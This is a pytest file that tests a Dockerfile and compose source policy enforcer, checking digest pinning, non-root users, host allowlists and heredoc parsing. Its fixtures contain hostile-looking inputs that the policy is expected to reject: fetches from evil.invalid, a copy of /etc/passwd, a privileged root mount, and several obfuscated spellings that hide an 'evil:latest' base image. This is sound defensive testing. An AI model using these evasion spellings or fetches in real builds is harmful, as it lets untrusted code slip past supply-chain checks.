from __future__ import annotations

import copy

import pytest

from tests.canonical_recipe_fixtures import canonical_example, source_policy_recipe
from vonk_agent_protocol.reason_codes.sources import SourcePolicyCode
from vonk_control.recipe_builds.common import inspect_package_source_policy
from vonk_control.source_bundles import generate_source_bundle, parse_source_bundle
from vonk_control.source_policy import (
    SourcePolicyError,
    dockerfile_base_images,
    dockerfile_build_inputs,
    enforce_build_source_policy,
    inspect_build_source_policy,
)


@pytest.fixture
def recipe() -> dict[str, object]:
    return source_policy_recipe()


def bundle_for(recipe: dict[str, object], dockerfile: str, **files: bytes):
    bundle = generate_source_bundle({"Dockerfile": dockerfile.encode(), **files})
    build = recipe["build"]
    assert isinstance(build, dict)
    context = build["context"]
    assert isinstance(context, dict)
    context["sha256"] = bundle.sha256
    context["expected_bytes"] = len(bundle.archive)
    return bundle


def test_digest_pinned_non_root_source_passes(recipe: dict[str, object]) -> None:
    bundle = bundle_for(
        recipe,
        "FROM ghcr.io/example/vllm@sha256:" + "a" * 64 + "\nUSER 10001:10001\n",
    )

    report = enforce_build_source_policy(recipe, bundle)

    assert report.passed is True
    assert report.dockerfile == "Dockerfile"


def test_absolute_copy_source_from_named_stage_passes(
    recipe: dict[str, object],
) -> None:
    bundle = bundle_for(
        recipe,
        "FROM docker.io/library/busybox@sha256:"
        + "a" * 64
        + " AS tools\n"
        + "FROM ghcr.io/example/runtime@sha256:"
        + "b" * 64
        + "\nCOPY --from=tools /bin/busybox /opt/runtime/busybox\n"
        + "USER 10001:10001\n",
    )

    report = enforce_build_source_policy(recipe, bundle)

    assert report.passed is True


@pytest.mark.parametrize(
    "dockerfile",
    [
        "FROM ghcr.io/example/vllm:latest\nUSER 10001\n",
        "FROM ghcr.io/example/vllm@sha256:" + "0" * 64 + "\nUSER 10001\n",
        "FROM ghcr.io/example/x@sha256:"
        + "a" * 64
        + "\nADD https://evil.invalid/x /x\nUSER 10001\n",
        "FROM ghcr.io/example/x@sha256:"
        + "a" * 64
        + "\nRUN --mount=type=secret echo x\nUSER 10001\n",
        "FROM ghcr.io/example/x@sha256:"
        + "a" * 64
        + "\nCOPY /etc/passwd /opt/runtime/passwd\nUSER 10001\n",
        "FROM ghcr.io/example/x@sha256:" + "a" * 64 + "\nUSER root\n",
    ],
)
def test_unsafe_dockerfile_is_rejected(
    recipe: dict[str, object], dockerfile: str
) -> None:
    bundle = bundle_for(recipe, dockerfile)

    with pytest.raises(SourcePolicyError) as caught:
        enforce_build_source_policy(recipe, bundle)

    assert not caught.value.report.passed
    repaired = bundle_for(recipe, _BASE + "USER 10001:10001\n")
    assert enforce_build_source_policy(recipe, repaired).passed


def test_unsafe_compose_is_rejected(recipe: dict[str, object]) -> None:
    compose = (
        b"services:\n  model:\n    privileged: true\n    volumes:\n      - /:/host\n"
    )
    bundle = bundle_for(
        recipe,
        "FROM ghcr.io/example/x@sha256:" + "a" * 64 + "\nUSER 10001\n",
        **{"compose.yaml": compose},
    )

    with pytest.raises(SourcePolicyError) as caught:
        enforce_build_source_policy(recipe, bundle)

    assert not caught.value.report.passed
    repaired = bundle_for(recipe, _BASE + "USER 10001:10001\n")
    assert enforce_build_source_policy(recipe, repaired).passed


def test_bundle_identity_must_match_recipe(recipe: dict[str, object]) -> None:
    bundle = bundle_for(
        recipe,
        "FROM ghcr.io/example/x@sha256:" + "a" * 64 + "\nUSER 10001\n",
    )
    changed = copy.deepcopy(recipe)
    changed_build = changed["build"]
    assert isinstance(changed_build, dict)
    changed_context = changed_build["context"]
    assert isinstance(changed_context, dict)
    changed_context["sha256"] = "b" * 64

    with pytest.raises(SourcePolicyError) as caught:
        enforce_build_source_policy(changed, bundle)

    assert not caught.value.report.passed
    repaired = bundle_for(recipe, _BASE + "USER 10001:10001\n")
    assert enforce_build_source_policy(recipe, repaired).passed


def test_public_build_refuses_a_url_outside_the_declared_host_allowlist(
    recipe: dict[str, object],
) -> None:
    recipe_build = recipe["build"]
    assert isinstance(recipe_build, dict)
    recipe_build["network"] = {
        "mode": "public",
        "hosts": ["archives.example"],
    }
    bundle = bundle_for(
        recipe,
        "FROM ghcr.io/example/x@sha256:"
        + "a" * 64
        + "\nRUN curl --fail https://undeclared.example/source.tar.gz -o /tmp/source\n"
        + "USER 10001\n",
    )

    with pytest.raises(SourcePolicyError) as caught:
        enforce_build_source_policy(recipe, bundle)

    assert not caught.value.report.passed
    repaired = bundle_for(recipe, _BASE + "USER 10001:10001\n")
    assert enforce_build_source_policy(recipe, repaired).passed


def test_public_build_accepts_only_urls_on_the_declared_host_allowlist(
    recipe: dict[str, object],
) -> None:
    recipe_build = recipe["build"]
    assert isinstance(recipe_build, dict)
    recipe_build["network"] = {
        "mode": "public",
        "hosts": ["archives.example"],
    }
    bundle = bundle_for(
        recipe,
        "FROM ghcr.io/example/x@sha256:"
        + "a" * 64
        + "\nRUN curl --fail https://archives.example/source.tar.gz -o /tmp/source\n"
        + "USER 10001\n",
    )

    assert enforce_build_source_policy(recipe, bundle).passed is True


def _package_bundle(dockerfile: str, **files: bytes):
    """A library package's build context, as CI and validation read it."""

    document = canonical_example("recipe-source-build.json")
    build = document["execution"]["build"]
    relative = build["dockerfile"].removeprefix(
        build["context"]["path"].rstrip("/") + "/"
    )
    bundle = generate_source_bundle({relative: dockerfile.encode(), **files})
    return document, parse_source_bundle(bundle.archive)


_BASE = "FROM ghcr.io/example/vllm@sha256:" + "a" * 64 + "\n"


def test_package_policy_accepts_what_the_controller_accepts() -> None:
    document, bundle = _package_bundle(_BASE + "USER 10001:10001\n")

    assert inspect_package_source_policy(document, bundle).passed is True


def test_package_policy_refuses_what_the_controller_refuses() -> None:
    document, bundle = _package_bundle(
        _BASE + "RUN cat > /etc/x <<EOF\nx\nEOF\nUSER 10001:10001\n"
    )

    report = inspect_package_source_policy(document, bundle)

    assert not report.passed
    valid_document, valid_bundle = _package_bundle(_BASE + "USER 10001:10001\n")
    assert inspect_package_source_policy(valid_document, valid_bundle).passed


def test_package_policy_refuses_a_bundle_the_catalog_does_not_name() -> None:
    document, bundle = _package_bundle(_BASE + "USER 10001:10001\n")

    report = inspect_package_source_policy(document, bundle, source_sha256="f" * 64)

    assert not report.passed
    valid_document, valid_bundle = _package_bundle(_BASE + "USER 10001:10001\n")
    assert inspect_package_source_policy(valid_document, valid_bundle).passed


_HEREDOC_BASE = "FROM ghcr.io/example/vllm@sha256:" + "a" * 64 + "\n"


@pytest.mark.parametrize(
    "line",
    [
        "RUN <<EOF\nx\nEOF",
        "RUN <<-EOF\nx\nEOF",
        "RUN <<'EOF'\nx\nEOF",
        'RUN <<"EOF"\nx\nEOF',
        "RUN python3 <<PY\nx\nPY",
        "RUN cat <<EOF > /x\nx\nEOF",
        # Stricter than Podman, which does not look into quotes here.
        'RUN ["sh", "-c", "grep <<EOF /x"]',
        "COPY <<EOF /x\nx\nEOF",
        "ADD <<EOF /x\nx\nEOF",
    ],
)
def test_real_heredocs_are_refused(recipe: dict[str, object], line: str) -> None:
    bundle = bundle_for(recipe, _HEREDOC_BASE + line + "\nUSER 10001:10001\n")

    with pytest.raises(SourcePolicyError) as caught:
        enforce_build_source_policy(recipe, bundle)

    assert not caught.value.report.passed
    repaired = bundle_for(recipe, _BASE + "USER 10001:10001\n")
    assert enforce_build_source_policy(recipe, repaired).passed


@pytest.mark.parametrize(
    "line",
    [
        "RUN awk '/<<.PY.$/' /x",
        'RUN awk "/<<EOF/" /x',
        "RUN sed -n '/<<-EOF/p' /x",
        "RUN grep -q '<<EOF' /x",
        # Podman's heredoc word begins with "<<" and holds no third "<".
        "RUN cat<<EOF",
        'RUN cat <<<"x"',
        "RUN bash -c 'cat <<<x'",
        "RUN echo $((1<<2))",
        "RUN echo a << ",
    ],
)
def test_non_heredoc_double_angle_is_accepted(
    recipe: dict[str, object], line: str
) -> None:
    bundle = bundle_for(recipe, _HEREDOC_BASE + line + "\nUSER 10001:10001\n")

    report = enforce_build_source_policy(recipe, bundle)

    assert report.passed is True


_BASE_IMAGE = "ghcr.io/example/vllm@sha256:" + "a" * 64


@pytest.mark.parametrize(
    "run",
    [
        'RUN python3 -c "\\\nfrom os import path"',
        # Podman drops comment and empty lines inside a continuation.
        'RUN python3 -c "\\\n# a comment\nfrom os import path"',
        'RUN python3 -c "\\\n\n  # a comment \\\nfrom os import path"',
    ],
)
def test_a_python_from_line_inside_a_run_is_not_a_base_image(
    recipe: dict[str, object], run: str
) -> None:
    dockerfile = f"FROM {_BASE_IMAGE}\n{run}\nUSER 10001:10001\n"

    assert enforce_build_source_policy(recipe, bundle_for(recipe, dockerfile)).passed
    assert [
        item["reference"] for item in dockerfile_build_inputs(dockerfile.encode())
    ] == [_BASE_IMAGE]


def test_a_comment_cannot_hide_the_rest_of_a_run(recipe: dict[str, object]) -> None:
    dockerfile = (
        f"FROM {_BASE_IMAGE}\nRUN true \\\n# note\n"
        "  && curl https://evil.invalid/x\nUSER 10001:10001\n"
    )

    report = inspect_build_source_policy(recipe, bundle_for(recipe, dockerfile))

    assert [finding.code for finding in report.findings] == [
        SourcePolicyCode.NETWORK_HOST
    ]


# Podman builds on ``evil:latest`` in each of these files.
_HIDDEN_BASES = [
    "FROM {base}\nRUN true \\\f\nFROM evil:latest",
    "FROM {base}\nRUN true \\\r\r\nFROM evil:latest",
    "FROM {base}\nRUN true \\\n\x1c# not a comment\nFROM evil:latest",
    "FROM {base}\n\f# a comment \\\nFROM evil:latest",
    "FROM {base}\nFR\\\nOM evil:latest",
    "# escape=`\nFROM {base}\nRUN true \\\nFROM evil:latest",
    "FROM {base}\nRUN cat<<E\nFROM evil:latest\nE",
    "FROM --platform='linux/arm64${X:+ {base} }' evil:latest",
]
_HIDDEN_BEHIND_HEREDOC = [
    "FROM {base}\nRUN true <<'#E'\nRUN a \\\n#E\nFROM evil:latest",
    "FROM {base}\nRUN <<'+E\\'\n+E\\\nFROM evil:latest",
    "FROM {base}\nRUN true ${X:-a \\<<'#E'}\nRUN a \\\n#E}\nFROM evil:latest",
    "FROM {base}\nRUN true <<\t'E\\'\nE\\\nFROM evil:latest",
]


@pytest.mark.parametrize("dockerfile", [*_HIDDEN_BASES, *_HIDDEN_BEHIND_HEREDOC])
def test_no_spelling_hides_a_base_image_from_the_policy(
    recipe: dict[str, object], dockerfile: str
) -> None:
    dockerfile = dockerfile.replace("{base}", _BASE_IMAGE) + "\nUSER 10001:10001\n"

    assert not inspect_build_source_policy(
        recipe, bundle_for(recipe, dockerfile)
    ).passed


@pytest.mark.parametrize("dockerfile", _HIDDEN_BASES)
def test_the_base_images_of_an_unreadable_file_are_not_guessed(dockerfile: str) -> None:
    with pytest.raises(ValueError):
        dockerfile_base_images(dockerfile.replace("{base}", _BASE_IMAGE).encode())


def test_build_inputs_name_each_pinned_image_and_platform_once() -> None:
    dockerfile = (
        f"FROM --platform=linux/amd64 {_BASE_IMAGE} AS tools\n"
        f"FROM {_BASE_IMAGE} AS build\nFROM scratch\nFROM {_BASE_IMAGE}\n"
    )

    assert dockerfile_build_inputs(dockerfile.encode()) == [
        {"kind": "oci-image", "reference": _BASE_IMAGE, "platform": platform}
        for platform in ("linux/amd64", "linux/arm64")
    ]
    with pytest.raises(ValueError):
        dockerfile_build_inputs(b"FROM ghcr.io/example/vllm:latest\n")
